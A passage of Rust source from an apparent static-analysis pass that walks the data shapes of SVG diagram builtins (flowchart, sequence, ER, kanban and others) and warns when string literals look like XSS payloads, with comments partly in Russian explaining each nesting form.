                    ));
                }
            }
        }
        // Scan `title` (org chart only — but scan defensively regardless
        // of allow_title, since a malicious caller could supply title to
        // diagram_tree too; the runtime still escapes it via svg_text if
        // it ends up in the output. Better to over-warn.)
        if allow_title {
            if let Some(title_expr) = fields.get("title") {
                if let Expr::StringLit { value: s, .. } = title_expr {
                    if let Some(reason) = detect_xss_payload(s) {
                        result.warnings.push(SpannedError::at_expr(
                            title_expr,
                            format!(
                                "security: {} data.{}.title string literal {} — runtime will escape, but review intent",
                                fn_name, path, reason
                            ),
                        ));
                    }
                }
            }
        } else {
            // Even for diagram_tree (allow_title=false), if a title is
            // present we should warn — it's not used, but its presence
            // in literal form is suspicious intent.
            if let Some(title_expr) = fields.get("title") {
                if let Expr::StringLit { value: s, .. } = title_expr {
                    if let Some(reason) = detect_xss_payload(s) {
                        result.warnings.push(SpannedError::at_expr(
                            title_expr,
                            format!(
                                "security: {} data.{}.title string literal {} — field not used by diagram_tree but review intent",
                                fn_name, path, reason
                            ),
                        ));
                    }
                }
            }
        }
        // Recurse into children (if present)
        if let Some(Expr::List {
            items: child_items, ..
        }) = fields.get("children")
        {
            for (i, child) in child_items.iter().enumerate() {
                let child_path = format!("{}.children[{}]", path, i);
                scan_tree_labels_recursive(fn_name, child, &child_path, allow_title, result);
            }
        }
    }
}

/// Наряд №81 Block 6 — scanner for `diagram_flowchart` data shape.
///
/// Flowchart data has TWO independent lists, each containing user text:
///   Struct {
///     nodes: List<Struct{id, label}>,
///     edges: List<Struct{from, to, label?}>,
///   }
///
/// We scan `nodes[].label` and `edges[].label` separately (the `id`,
/// `from`, `to` fields are identifiers used for graph topology, not
/// rendered text — but we scan them defensively too, since a literal
/// `<script>` in an id field is still suspicious intent even if it
/// wouldn't reach the output).
///
/// Both lists are scanned to WARNINGs (runtime escapes label text via
/// escape_html_chars — defense-in-depth, same as chart_*).
fn scan_flowchart_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::StructLit { fields, .. }) = args.first() {
        // nodes: List<Struct{id, label}>
        if let Some(Expr::List {
            items: node_items, ..
        }) = fields.get("nodes")
        {
            for (i, item) in node_items.iter().enumerate() {
                if let Expr::StructLit {
                    fields: node_fields,
                    ..
                } = item
                {
                    // Scan id (defensive — not rendered, but suspicious if payload)
                    if let Some(id_expr) = node_fields.get("id") {
                        if let Expr::StringLit { value: s, .. } = id_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    id_expr,
                                    format!(
                                        "security: {} data.nodes[{}].id string literal {} — field not rendered but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                    // Scan label (rendered — primary injection vector)
                    if let Some(label_expr) = node_fields.get("label") {
                        if let Expr::StringLit { value: s, .. } = label_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    label_expr,
                                    format!(
                                        "security: {} data.nodes[{}].label string literal {} — runtime will escape, but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                }
            }
        }
        // edges: List<Struct{from, to, label?}>
        if let Some(Expr::List {
            items: edge_items, ..
        }) = fields.get("edges")
        {
            for (i, item) in edge_items.iter().enumerate() {
                if let Expr::StructLit {
                    fields: edge_fields,
                    ..
                } = item
                {
                    // from/to are identifiers (defensive scan)
                    for ident_key in &["from", "to"] {
                        if let Some(ident_expr) = edge_fields.get(*ident_key) {
                            if let Expr::StringLit { value: s, .. } = ident_expr {
                                if let Some(reason) = detect_xss_payload(s) {
                                    result.warnings.push(SpannedError::at_expr(
                                        ident_expr,
                                        format!(
                                            "security: {} data.edges[{}].{} string literal {} — field not rendered but review intent",
                                            fn_name, i, ident_key, reason
                                        ),
                                    ));
                                }
                            }
                        }
                    }
                    // label is rendered as edge midpoint text
                    if let Some(label_expr) = edge_fields.get("label") {
                        if let Expr::StringLit { value: s, .. } = label_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    label_expr,
                                    format!(
                                        "security: {} data.edges[{}].label string literal {} — runtime will escape, but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                }
            }
        }
    }
}

/// Наряд №81 Block 6 — scanner for `diagram_layers` data shape.
///
/// Flat list of structs:
///   List<Struct{label, description?}>
///
/// Both `label` and `description` are rendered as text — both must be
/// scanned. Uses the same per-struct pattern as scan_chart_labels but
/// checks TWO fields instead of one.
fn scan_layers_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::List { items, .. }) = args.first() {
        for (i, item) in items.iter().enumerate() {
            if let Expr::StructLit { fields, .. } = item {
                // label (always rendered)
                if let Some(label_expr) = fields.get("label") {
                    if let Expr::StringLit { value: s, .. } = label_expr {
                        if let Some(reason) = detect_xss_payload(s) {
                            result.warnings.push(SpannedError::at_expr(
                                label_expr,
                                format!(
                                    "security: {} data[{}].label string literal {} — runtime will escape, but review intent",
                                    fn_name, i, reason
                                ),
                            ));
                        }
                    }
                }
                // description (rendered, optional)
                if let Some(description_expr) = fields.get("description") {
                    if let Expr::StringLit { value: s, .. } = description_expr {
                        if let Some(reason) = detect_xss_payload(s) {
                            result.warnings.push(SpannedError::at_expr(
                                description_expr,
                                format!(
                                    "security: {} data[{}].description string literal {} — runtime will escape, but review intent",
                                    fn_name, i, reason
                                ),
                            ));
                        }
                    }
                }
            }
        }
    }
}

/// Наряд №82 Block 6 — scanner for `diagram_sequence` data shape.
///
/// Sequence has TWO independent lists, each containing user text:
///   Struct {
///     actors:   List<String>,                         // scan each StringLit directly
///     messages: List<Struct{from, to, label?}>,       // scan messages[].label
///   }
///
/// `actors` is a `List<String>` (NOT `List<Struct>`) — this is the
/// special case called out in the narazd spec: "список строк — не забыть,
/// это другая форма, чем везде остальные". The scanner walks each
/// StringLit in actors[] directly (no struct unwrap), unlike
/// scan_chart_labels/scan_layers_labels which expect StructLit elements.
///
/// `messages[].label` is the only rendered text field in messages;
/// `from`/`to` are identifier strings used for actor lookup, not
/// rendered — but we scan them defensively (same pattern as
/// scan_flowchart_labels for edges[].from/to).
///
/// All findings are WARNINGs (runtime escapes via escape_html_chars —
/// defense-in-depth, not a hard error).
fn scan_sequence_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::StructLit { fields, .. }) = args.first() {
        // actors: List<String> — scan each StringLit directly (no struct
        // unwrap, this is the spec's "list of strings, not list of structs"
        // special case).
        if let Some(Expr::List {
            items: actor_items, ..
        }) = fields.get("actors")
        {
            for (i, actor) in actor_items.iter().enumerate() {
                if let Expr::StringLit { value: s, .. } = actor {
                    if let Some(reason) = detect_xss_payload(s) {
                        result.warnings.push(SpannedError::at_expr(
                            actor,
                            format!(
                                "security: {} data.actors[{}] string literal {} — runtime will escape, but review intent",
                                fn_name, i, reason
                            ),
                        ));
                    }
                }
            }
        }
        // messages: List<Struct{from, to, label?}> — scan from/to
        // defensively (identifiers, not rendered) and label as primary
        // (rendered edge label at midpoint).
        if let Some(Expr::List {
            items: msg_items, ..
        }) = fields.get("messages")
        {
            for (i, item) in msg_items.iter().enumerate() {
                if let Expr::StructLit {
                    fields: msg_fields, ..
                } = item
                {
                    // from/to (defensive — identifiers, not rendered)
                    for ident_key in &["from", "to"] {
                        if let Some(ident_expr) = msg_fields.get(*ident_key) {
                            if let Expr::StringLit { value: s, .. } = ident_expr {
                                if let Some(reason) = detect_xss_payload(s) {
                                    result.warnings.push(SpannedError::at_expr(
                                        ident_expr,
                                        format!(
                                            "security: {} data.messages[{}].{} string literal {} — field not rendered but review intent",
                                            fn_name, i, ident_key, reason
                                        ),
                                    ));
                                }
                            }
                        }
                    }
                    // label (rendered as edge midpoint text)
                    if let Some(label_expr) = msg_fields.get("label") {
                        if let Expr::StringLit { value: s, .. } = label_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    label_expr,
                                    format!(
                                        "security: {} data.messages[{}].label string literal {} — runtime will escape, but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                }
            }
        }
    }
}

/// Наряд №82 Block 6 — scanner for `diagram_gantt` data shape.
///
/// Gantt is a flat list of structs with exactly ONE string field:
///   List<Struct{task: String, start: Float, duration: Float}>
///
/// Only `task` is rendered (as the bar label). `start`/`duration` are
/// floats used for geometry — never reach SVG output. We scan `task`
/// as a WARNING (runtime escapes via escape_html_chars — same as
/// scan_chart_labels scans `label`, just under a different field name).
///
/// Implementation note: this is essentially scan_chart_labels with the
/// field name changed from "label" to "task". We could parametrize
/// scan_chart_labels to take a field name, but the existing call sites
/// all use "label" — keeping a separate function preserves the
/// self-documenting nature of each scanner and avoids changing
/// behavior for the five existing chart_* builtins.
fn scan_gantt_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::List { items, .. }) = args.first() {
        for (i, item) in items.iter().enumerate() {
            if let Expr::StructLit { fields, .. } = item {
                // task is the only string field; start/duration are floats
                if let Some(task_expr) = fields.get("task") {
                    if let Expr::StringLit { value: s, .. } = task_expr {
                        if let Some(reason) = detect_xss_payload(s) {
                            result.warnings.push(SpannedError::at_expr(
                                task_expr,
                                format!(
                                    "security: {} data[{}].task string literal {} — runtime will escape, but review intent",
                                    fn_name, i, reason
                                ),
                            ));
                        }
                    }
                }
            }
        }
    }
}

/// Наряд №82 Block 6 — scanner for `diagram_timeline` data shape.
///
/// Timeline is a flat list of structs with THREE string fields:
///   List<Struct{date: String, label: String, description?: String}>
///
/// All three are rendered as text (`date` and `label` always, `description`
/// when present). All three must be scanned. Same per-struct walk pattern
/// as scan_layers_labels — extended to check `date` as the first field.
fn scan_timeline_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::List { items, .. }) = args.first() {
        for (i, item) in items.iter().enumerate() {
            if let Expr::StructLit { fields, .. } = item {
                // date (always rendered, above/below the dot)
                if let Some(date_expr) = fields.get("date") {
                    if let Expr::StringLit { value: s, .. } = date_expr {
                        if let Some(reason) = detect_xss_payload(s) {
                            result.warnings.push(SpannedError::at_expr(
                                date_expr,
                                format!(
                                    "security: {} data[{}].date string literal {} — runtime will escape, but review intent",
                                    fn_name, i, reason
                                ),
                            ));
                        }
                    }
                }
                // label (always rendered)
                if let Some(label_expr) = fields.get("label") {
                    if let Expr::StringLit { value: s, .. } = label_expr {
                        if let Some(reason) = detect_xss_payload(s) {
                            result.warnings.push(SpannedError::at_expr(
                                label_expr,
                                format!(
                                    "security: {} data[{}].label string literal {} — runtime will escape, but review intent",
                                    fn_name, i, reason
                                ),
                            ));
                        }
                    }
                }
                // description (rendered, optional)
                if let Some(description_expr) = fields.get("description") {
                    if let Expr::StringLit { value: s, .. } = description_expr {
                        if let Some(reason) = detect_xss_payload(s) {
                            result.warnings.push(SpannedError::at_expr(
                                description_expr,
                                format!(
                                    "security: {} data[{}].description string literal {} — runtime will escape, but review intent",
                                    fn_name, i, reason
                                ),
                            ));
                        }
                    }
                }
            }
        }
    }
}

/// Наряд №83 Block 6 — scanner for `diagram_venn` data shape.
///
/// Venn has a nested structure with a TOP-LEVEL string field:
///   Struct {
///     circles:      List<Struct{label: String, value?: Float}>,
///     overlap_label: String?,                          ← TOP-LEVEL, not in list
///   }
///
/// `overlap_label` is the spec-called-out "easy to forget" case: it's a
/// field on the outer Struct, not an element of `circles[]`. A scanner
/// that only walks List elements would miss it entirely. We scan it
/// separately as a top-level StringLit field.
///
/// `circles[].label` is rendered inside each circle (offset from center).
/// `circles[].value` is a Float — never rendered as text, skipped.
///
/// All findings are WARNINGs (runtime escapes via escape_html_chars —
/// defense-in-depth, not a hard error).
fn scan_venn_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::StructLit { fields, .. }) = args.first() {
        // circles: List<Struct{label, value?}> — scan each circle's label
        if let Some(Expr::List {
            items: circle_items,
            ..
        }) = fields.get("circles")
        {
            for (i, item) in circle_items.iter().enumerate() {
                if let Expr::StructLit {
                    fields: circle_fields,
                    ..
                } = item
                {
                    if let Some(label_expr) = circle_fields.get("label") {
                        if let Expr::StringLit { value: s, .. } = label_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    label_expr,
                                    format!(
                                        "security: {} data.circles[{}].label string literal {} — runtime will escape, but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                }
            }
        }
        // overlap_label — TOP-LEVEL field (the spec's "don't forget" case).
        // This is NOT inside the circles list; a scanner that only walks
        // list elements would miss it.
        if let Some(overlap_expr) = fields.get("overlap_label") {
            if let Expr::StringLit { value: s, .. } = overlap_expr {
                if let Some(reason) = detect_xss_payload(s) {
                    result.warnings.push(SpannedError::at_expr(
                        overlap_expr,
                        format!(
                            "security: {} data.overlap_label string literal {} — runtime will escape, but review intent",
                            fn_name, reason
                        ),
                    ));
                }
            }
        }
    }
}

/// Наряд №83 Block 6 — scanner for `diagram_quadrant` data shape.
///
/// Quadrant has TWO top-level string fields PLUS a nested list:
///   Struct {
///     x_axis_label: String,                            ← TOP-LEVEL
///     y_axis_label: String,                            ← TOP-LEVEL
///     items: List<Struct{label: String, x: Float, y: Float}>,
///   }
///
/// Both `x_axis_label` and `y_axis_label` are TOP-LEVEL fields (the spec
/// calls them out as "поля верхнего уровня, не элементы списка, легко
/// забыть"). A scanner that only walks List elements would miss BOTH.
///
/// `items[].label` is rendered next to each point marker. `items[].x`
/// and `items[].y` are Floats — geometry, never rendered as text, skipped.
///
/// All findings are WARNINGs (runtime escapes via escape_html_chars —
/// defense-in-depth, not a hard error).
fn scan_quadrant_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::StructLit { fields, .. }) = args.first() {
        // x_axis_label — top-level, easy to forget
        if let Some(x_axis_expr) = fields.get("x_axis_label") {
            if let Expr::StringLit { value: s, .. } = x_axis_expr {
                if let Some(reason) = detect_xss_payload(s) {
                    result.warnings.push(SpannedError::at_expr(
                        x_axis_expr,
                        format!(
                            "security: {} data.x_axis_label string literal {} — runtime will escape, but review intent",
                            fn_name, reason
                        ),
                    ));
                }
            }
        }
        // y_axis_label — top-level, easy to forget
        if let Some(y_axis_expr) = fields.get("y_axis_label") {
            if let Expr::StringLit { value: s, .. } = y_axis_expr {
                if let Some(reason) = detect_xss_payload(s) {
                    result.warnings.push(SpannedError::at_expr(
                        y_axis_expr,
                        format!(
                            "security: {} data.y_axis_label string literal {} — runtime will escape, but review intent",
                            fn_name, reason
                        ),
                    ));
                }
            }
        }
        // items: List<Struct{label, x, y}> — scan each item's label
        if let Some(Expr::List {
            items: item_list, ..
        }) = fields.get("items")
        {
            for (i, item) in item_list.iter().enumerate() {
                if let Expr::StructLit {
                    fields: item_fields,
                    ..
                } = item
                {
                    if let Some(label_expr) = item_fields.get("label") {
                        if let Expr::StringLit { value: s, .. } = label_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    label_expr,
                                    format!(
                                        "security: {} data.items[{}].label string literal {} — runtime will escape, but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                }
            }
        }
    }
}

/// Наряд №83 Block 6 — scanner for `diagram_medallion` data shape.
///
/// Medallion is a flat list of structs:
///   List<Struct{icon: String?, label: String, value?: Float}>
///
/// `label` is rendered below each medallion — primary scan target.
/// `icon` is a CONTROLLED ENUM (validated at runtime against the generated
/// svg_icon vocabulary — №1042) — NOT user free-form text, explicitly NOT
/// scanned per the spec ("icon не сканировать как текст — это controlled
/// enum-подобное значение"). If a user passes `<script>` as an icon name,
/// the runtime rejects it with an "unknown icon name" error before any
/// SVG output is produced.
/// `value` is a Float — never rendered as text, skipped.
///
/// This scanner is essentially scan_chart_labels (single `label` field
/// per struct). We keep it as a separate function for self-documenting
/// naming and to leave room for medallion-specific extensions later.
fn scan_medallion_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::List { items, .. }) = args.first() {
        for (i, item) in items.iter().enumerate() {
            if let Expr::StructLit { fields, .. } = item {
                // label — rendered below the medallion (primary target)
                if let Some(label_expr) = fields.get("label") {
                    if let Expr::StringLit { value: s, .. } = label_expr {
                        if let Some(reason) = detect_xss_payload(s) {
                            result.warnings.push(SpannedError::at_expr(
                                label_expr,
                                format!(
                                    "security: {} data[{}].label string literal {} — runtime will escape, but review intent",
                                    fn_name, i, reason
                                ),
                            ));
                        }
                    }
                }
                // NOTE: `icon` is intentionally NOT scanned here. It is a
                // controlled enum (one of the generated svg_icon vocabulary
                // names, №1042), validated at runtime via icon_glyph() before
                // any SVG output.
                // Scanning it as text would produce false positives for
                // legitimate icon names that happen to contain angle brackets
                // (none currently do, but the principle holds).
            }
        }
    }
}

/// Наряд №84 Block 7 — scanner for `diagram_er` data shape.
///
/// ER has two lists, each with rendered text:
///   Struct {
///     entities:  List<Struct{name: String, fields: List<String>}>,
///     relations: List<Struct{from: String, to: String, label?: String}>,
///   }
///
/// The novel case here is `entities[].fields` — a `List<String>` NESTED
/// INSIDE a struct field. This is the THIRD nesting form in the SVG
/// suite (after top-level `List<String>` in diagram_sequence.actors,
/// and `List<Struct>` everywhere else). A scanner that only walks one
/// level of struct fields would miss `fields[]` entirely — each field
/// name is rendered as a separate line inside the entity box, so an
/// injection in `fields[2]` would reach the SVG output.
///
/// We walk per-entity: scan `name` (rendered in the header bar), then
/// iterate `fields[]` and scan each `StringLit` element directly (no
/// struct unwrap — same approach as scan_sequence_labels.actors).
///
/// `relations[].label` is rendered at the connector midpoint (same as
/// flowchart edges). `relations[].from` and `.to` are entity-name
/// identifiers, scanned defensively (not rendered, but suspicious if
/// they contain a payload).
///
/// All findings are WARNINGs (runtime escapes via escape_html_chars —
/// defense-in-depth, not a hard error).
fn scan_er_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::StructLit { fields, .. }) = args.first() {
        // entities: List<Struct{name, fields: List<String>}>
        if let Some(Expr::List {
            items: entity_items,
            ..
        }) = fields.get("entities")
        {
            for (i, item) in entity_items.iter().enumerate() {
                if let Expr::StructLit {
                    fields: entity_fields,
                    ..
                } = item
                {
                    // name — rendered in the entity header bar (primary target)
                    if let Some(name_expr) = entity_fields.get("name") {
                        if let Expr::StringLit { value: s, .. } = name_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    name_expr,
                                    format!(
                                        "security: {} data.entities[{}].name string literal {} — runtime will escape, but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                    // fields: List<String> NESTED inside a struct field —
                    // the third nesting form. Each StringLit is rendered
                    // as a separate line inside the entity box.
                    if let Some(Expr::List {
                        items: field_items, ..
                    }) = entity_fields.get("fields")
                    {
                        for (j, f_item) in field_items.iter().enumerate() {
                            if let Expr::StringLit { value: s, .. } = f_item {
                                if let Some(reason) = detect_xss_payload(s) {
                                    result.warnings.push(SpannedError::at_expr(
                                        f_item,
                                        format!(
                                            "security: {} data.entities[{}].fields[{}] string literal {} — runtime will escape, but review intent",
                                            fn_name, i, j, reason
                                        ),
                                    ));
                                }
                            }
                        }
                    }
                }
            }
        }
        // relations: List<Struct{from, to, label?}> — same shape as
        // diagram_flowchart.edges. Scan from/to defensively, label as primary.
        if let Some(Expr::List {
            items: rel_items, ..
        }) = fields.get("relations")
        {
            for (i, item) in rel_items.iter().enumerate() {
                if let Expr::StructLit {
                    fields: rel_fields, ..
                } = item
                {
                    for ident_key in &["from", "to"] {
                        if let Some(ident_expr) = rel_fields.get(*ident_key) {
                            if let Expr::StringLit { value: s, .. } = ident_expr {
                                if let Some(reason) = detect_xss_payload(s) {
                                    result.warnings.push(SpannedError::at_expr(
                                        ident_expr,
                                        format!(
                                            "security: {} data.relations[{}].{} string literal {} — field not rendered but review intent",
                                            fn_name, i, ident_key, reason
                                        ),
                                    ));
                                }
                            }
                        }
                    }
                    if let Some(label_expr) = rel_fields.get("label") {
                        if let Expr::StringLit { value: s, .. } = label_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    label_expr,
                                    format!(
                                        "security: {} data.relations[{}].label string literal {} — runtime will escape, but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                }
            }
        }
    }
}

/// scan_kanban_labels — Наряд №1047 (issue #2168): the FOURTH nesting
/// form. Walks Struct{columns: List<Struct{label, cards: List<Struct{
/// label, meta?}}>}> and checks every rendered string literal: the
/// column label (the header), the card label and the card meta (the
/// gray mono subtitle). All three are escaped at runtime
/// (escape_html_chars); the AST lint surfaces the intent as a WARNING
/// (defense-in-depth, same discipline as every SVG text surface).
fn scan_kanban_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::StructLit { fields, .. }) = args.first() {
        if let Some(Expr::List {
            items: column_items,
            ..
        }) = fields.get("columns")
        {
            for (i, col) in column_items.iter().enumerate() {
                if let Expr::StructLit {
                    fields: col_fields, ..
                } = col
                {
                    if let Some(label_expr) = col_fields.get("label") {
                        if let Expr::StringLit { value: s, .. } = label_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    label_expr,
                                    format!(
                                        "security: {} data.columns[{}].label string literal {} — runtime will escape, but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                    if let Some(Expr::List {
                        items: card_items, ..
                    }) = col_fields.get("cards")
                    {
                        for (j, card) in card_items.iter().enumerate() {
                            if let Expr::StructLit {
                                fields: card_fields,
                                ..
                            } = card
                            {
                                for key in ["label", "meta"] {
                                    if let Some(text_expr) = card_fields.get(key) {
                                        if let Expr::StringLit { value: s, .. } = text_expr {
                                            if let Some(reason) = detect_xss_payload(s) {
                                                result.warnings.push(SpannedError::at_expr(
                                                    text_expr,
                                                    format!(
                                                        "security: {} data.columns[{}].cards[{}].{} string literal {} — runtime will escape, but review intent",
                                                        fn_name, i, j, key, reason
                                                    ),
                                                ));
                                            }
                                        }
                                    }
                                }
                            }
                        }
                    }
                }
            }
        }
    }
}

/// scan_wardley_labels — Наряд №1048 (issue #2169): the strategic map.
/// Two rendered surfaces: components[].label (the SAME flat
/// List<Struct{label, x, y}> shape as diagram_layers — checked with
/// the layers logic inline) and stages[] (a direct List<String> of the
/// zone captions — the scan_sequence_actors form). links[].from/to are
/// references into the component labels, not rendered text — the
/// runtime refuses unknown endpoints by name, so the surface is closed
/// there; the AST lint stays on the rendered strings only.
fn scan_wardley_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::StructLit { fields, .. }) = args.first() {
        if let Some(Expr::List {
            items: component_items,
            ..
        }) = fields.get("components")
        {
            for (i, item) in component_items.iter().enumerate() {
                if let Expr::StructLit {
                    fields: comp_fields,
                    ..
                } = item
                {
                    if let Some(label_expr) = comp_fields.get("label") {
                        if let Expr::StringLit { value: s, .. } = label_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    label_expr,
                                    format!(
                                        "security: {} data.components[{}].label string literal {} — runtime will escape, but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                }
            }
        }
        if let Some(Expr::List {
            items: stage_items, ..
        }) = fields.get("stages")
        {
            for (i, stage) in stage_items.iter().enumerate() {
                if let Expr::StringLit { value: s, .. } = stage {
                    if let Some(reason) = detect_xss_payload(s) {
                        result.warnings.push(SpannedError::at_expr(
                            stage,
                            format!(
                                "security: {} data.stages[{}] string literal {} — runtime will escape, but review intent",
                                fn_name, i, reason
                            ),
                        ));
                    }
                }
            }
        }
    }
}

/// Наряд №84 Block 7 — scanner for `diagram_state` data shape.
///
/// State has TWO independent text sources plus a top-level optional:
///   Struct {
///     states:      List<String>,                              // scan each StringLit
///     transitions: List<Struct{from, to, label?}>,            // scan transitions[].label
///     initial:     String?,                                   // TOP-LEVEL field, like venn.overlap_label
///   }
///
/// `states[]` is `List<String>` (same form as diagram_sequence.actors —
/// scan each StringLit directly, no struct unwrap).
/// `transitions[].label` is rendered at the connector midpoint (self-
/// loops render the label above the loop arc — same scan rule applies).
/// `transitions[].from`/`.to` are state-name identifiers, scanned
/// defensively (not rendered).
/// `initial` is a TOP-LEVEL `String?` field — easy to forget, called
/// out explicitly in the spec. We scan it separately at the outer
/// StructLit level (not inside any list).
///
/// All findings are WARNINGs (runtime escapes via escape_html_chars —
/// defense-in-depth, not a hard error).
fn scan_state_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::StructLit { fields, .. }) = args.first() {
        // states: List<String> — scan each StringLit directly
        if let Some(Expr::List {
            items: state_items, ..
        }) = fields.get("states")
        {
            for (i, state) in state_items.iter().enumerate() {
                if let Expr::StringLit { value: s, .. } = state {
                    if let Some(reason) = detect_xss_payload(s) {
                        result.warnings.push(SpannedError::at_expr(
                            state,
                            format!(
                                "security: {} data.states[{}] string literal {} — runtime will escape, but review intent",
                                fn_name, i, reason
                            ),
                        ));
                    }
                }
            }
        }
        // transitions: List<Struct{from, to, label?}> — same pattern as
        // diagram_flowchart.edges / diagram_sequence.messages.
        if let Some(Expr::List {
            items: trans_items, ..
        }) = fields.get("transitions")
        {
            for (i, item) in trans_items.iter().enumerate() {
                if let Expr::StructLit {
                    fields: trans_fields,
                    ..
                } = item
                {
                    for ident_key in &["from", "to"] {
                        if let Some(ident_expr) = trans_fields.get(*ident_key) {
                            if let Expr::StringLit { value: s, .. } = ident_expr {
                                if let Some(reason) = detect_xss_payload(s) {
                                    result.warnings.push(SpannedError::at_expr(
                                        ident_expr,
                                        format!(
                                            "security: {} data.transitions[{}].{} string literal {} — field not rendered but review intent",
                                            fn_name, i, ident_key, reason
                                        ),
                                    ));
                                }
                            }
                        }
                    }
                    if let Some(label_expr) = trans_fields.get("label") {
                        if let Expr::StringLit { value: s, .. } = label_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    label_expr,
                                    format!(
                                        "security: {} data.transitions[{}].label string literal {} — runtime will escape, but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                }
            }
        }
        // initial — TOP-LEVEL String? field (the spec's "easy to forget" case,
        // same category as diagram_venn.overlap_label). It's rendered as the
        // entry-arrow target state name, but ALSO drawn near the initial node.
        if let Some(initial_expr) = fields.get("initial") {
            if let Expr::StringLit { value: s, .. } = initial_expr {
                if let Some(reason) = detect_xss_payload(s) {
                    result.warnings.push(SpannedError::at_expr(
                        initial_expr,
                        format!(
                            "security: {} data.initial string literal {} — runtime will escape, but review intent",
                            fn_name, reason
                        ),
                    ));
                }
            }
        }
    }
}

/// Наряд №84 Block 7 — scanner for `diagram_swimlane` data shape.
///
/// Swimlane has TWO lists, each containing user text:
///   Struct {
///     lanes: List<String>,                              // scan each StringLit
///     steps: List<Struct{lane, label, order}>,          // scan steps[].label
///   }
///
/// `lanes[]` is `List<String>` (same form as diagram_sequence.actors
/// and diagram_state.states — scan each StringLit directly).
/// `steps[].label` is rendered inside each step pill (primary target).
/// `steps[].lane` is a lane-name identifier (defensive scan — not
/// rendered, but suspicious if it carries a payload).
/// `steps[].order` is a Float — geometry, never rendered as text, skipped.
///
/// All findings are WARNINGs (runtime escapes via escape_html_chars —
/// defense-in-depth, not a hard error).
fn scan_swimlane_labels(fn_name: &str, args: &[Expr], result: &mut AnalysisResult) {
    if let Some(Expr::StructLit { fields, .. }) = args.first() {
        // lanes: List<String> — scan each StringLit directly
        if let Some(Expr::List {
            items: lane_items, ..
        }) = fields.get("lanes")
        {
            for (i, lane) in lane_items.iter().enumerate() {
                if let Expr::StringLit { value: s, .. } = lane {
                    if let Some(reason) = detect_xss_payload(s) {
                        result.warnings.push(SpannedError::at_expr(
                            lane,
                            format!(
                                "security: {} data.lanes[{}] string literal {} — runtime will escape, but review intent",
                                fn_name, i, reason
                            ),
                        ));
                    }
                }
            }
        }
        // steps: List<Struct{lane, label, order}> — scan lane defensively,
        // label as primary. order is Float, skipped.
        if let Some(Expr::List {
            items: step_items, ..
        }) = fields.get("steps")
        {
            for (i, item) in step_items.iter().enumerate() {
                if let Expr::StructLit {
                    fields: step_fields,
                    ..
                } = item
                {
                    // lane — defensive (identifier, not rendered as free text)
                    if let Some(lane_expr) = step_fields.get("lane") {
                        if let Expr::StringLit { value: s, .. } = lane_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    lane_expr,
                                    format!(
                                        "security: {} data.steps[{}].lane string literal {} — field not rendered but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                    // label — rendered inside the step pill (primary target)
                    if let Some(label_expr) = step_fields.get("label") {
                        if let Expr::StringLit { value: s, .. } = label_expr {
                            if let Some(reason) = detect_xss_payload(s) {
                                result.warnings.push(SpannedError::at_expr(
                                    label_expr,
                                    format!(
                                        "security: {} data.steps[{}].label string literal {} — runtime will escape, but review intent",
                                        fn_name, i, reason
                                    ),
                                ));
                            }
                        }
                    }
                }
            }
        }
    }
}

/// Walk an expression and run the security check on every FnCall node.
fn walk_expr_for_svg_security(expr: &Expr, result: &mut AnalysisResult, ctx: &str) {
    match expr {
        Expr::FnCall { name, args, .. } => {
            // Check string-literal arguments to SVG builtins
            if SVG_AUTO_ESCAPE_BUILTINS.contains(&name.as_str()) {
                if let Some(content_idx) = auto_escaped_arg_index(name) {
                    if let Some(content_expr) = args.get(content_idx) {
